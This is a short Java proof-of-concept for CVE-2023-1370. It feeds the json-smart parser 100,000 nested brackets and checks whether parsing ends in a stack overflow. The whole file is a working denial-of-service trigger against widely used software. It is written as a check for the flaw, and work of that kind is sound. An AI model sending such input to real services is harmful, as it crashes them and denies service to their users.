// CVE-2023-1370: the parser recurses once for every nested array, so deeply
// nested input overflows the stack instead of being rejected.
import net.minidev.json.JSONValue;
import net.minidev.json.parser.ParseException;

public class Poc {
    public static void main(String[] args) {
        int depth = 100000;
        StringBuilder json = new StringBuilder(2 * depth);
        for (int i = 0; i < depth; i++) {
            json.append('[');
        }
        for (int i = 0; i < depth; i++) {
            json.append(']');
        }
        try {
            JSONValue.parseWithException(json.toString());
            System.out.println("not triggered: the input was parsed");
        } catch (ParseException e) {
            System.out.println("not triggered: the input was rejected: " + e.getMessage());
        } catch (StackOverflowError e) {
            System.err.println("triggered: StackOverflowError at nesting depth " + depth);
            System.exit(1);
        }
    }
}
